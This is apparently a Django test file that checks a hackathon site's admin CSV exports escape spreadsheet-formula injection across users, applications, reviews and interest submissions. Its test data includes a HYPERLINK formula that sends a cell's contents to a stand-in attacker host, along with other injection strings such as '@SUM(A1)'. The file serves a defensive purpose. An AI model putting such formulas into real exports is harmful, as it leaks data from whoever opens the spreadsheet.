import csv
import io

from django.contrib import admin
from django.test import TestCase
from django.urls import reverse
from import_export.admin import ExportMixin
from import_export.formats.base_formats import CSV

from event.models import InterestSubmission, UserActivity, User
from hackathon_site.exports import EscapeFormulasMixin, escape_formula
from hackathon_site.tests import SetupUserMixin
from registration.models import Application
from review.models import Review

FORMULA = '=HYPERLINK("http://attacker.example/?"&A1,"Click")'


class EscapeFormulaTestCase(TestCase):
    def test_escapes_text_that_starts_like_a_formula(self):
        for value in (FORMULA, "+1+2", "-1+2", "@SUM(A1)", "\t=1", "\r=1"):
            with self.subTest(value=value):
                self.assertEqual(escape_formula(value), "'" + value)

    def test_leaves_other_values_alone(self):
        for value in ("Foo", "O'Brien", "a=b", "", 12, -5, None, True):
            with self.subTest(value=value):
                self.assertEqual(escape_formula(value), value)


class AdminExportTestCase(SetupUserMixin, TestCase):
    def _export(self, model):
        resource = admin.site._registry[model].get_export_resource_class()()
        return CSV().export_data(resource.export(model.objects.all()))

    def assertEscaped(self, exported, value=FORMULA):
        cells = [cell for row in csv.reader(io.StringIO(exported)) for cell in row]
        self.assertIn("'" + value, cells)
        for cell in cells:
            self.assertFalse(cell.startswith(("=", "+", "-", "@")), cell)

    def test_every_export_escapes_formulas(self):
        """Including exports added later"""
        exports = [
            (model, model_admin)
            for model, model_admin in admin.site._registry.items()
            if isinstance(model_admin, ExportMixin)
        ]
        self.assertGreaterEqual(len(exports), 5)
        for model, model_admin in exports:
            with self.subTest(model=model.__name__):
                self.assertTrue(
                    issubclass(
                        model_admin.get_export_resource_class(), EscapeFormulasMixin
                    )
                )

    def test_users_and_applications(self):
        self.user.first_name = FORMULA
        self.user.last_name = "-2+3"
        self.user.save()
        application = self._apply_as_user(self.user, school="@SUM(A1)")

        self.assertEscaped(self._export(User))
        exported = self._export(Application)
        self.assertEscaped(exported)
        self.assertEscaped(exported, "-2+3")
        self.assertEscaped(exported, "@SUM(A1)")

        self._review(application=application, reviewer_comments="+1+2")
        exported = self._export(Review)
        self.assertEscaped(exported)
        self.assertEscaped(exported, "+1+2")

    def test_interest_submissions(self):
        InterestSubmission.objects.create(
            first_name="=1+2",
            last_name="@cmd",
            email="foo@bar.com",
            age=18,
            phone_number="1234567890",
            school=FORMULA,
            study_level="graduate",
            country="Canada",
        )
        exported = self._export(InterestSubmission)
        self.assertEscaped(exported)
        self.assertEscaped(exported, "=1+2")
        self.assertEscaped(exported, "@cmd")

    def test_user_activity(self):
        UserActivity.objects.create(user=self.user)
        exported = self._export(UserActivity)
        self.assertIn(str(self.user.pk), exported)

    def test_export_view(self):
        """The file staff download from the admin is escaped too"""
        self.user.first_name = FORMULA
        self.user.is_staff = True
        self.user.is_superuser = True
        self.user.save()
        self._login()
        response = self.client.post(
            reverse("admin:auth_user_export"), {"file_format": "0"}
        )
        self.assertEqual(response.status_code, 200)
        self.assertEscaped(response.content.decode())
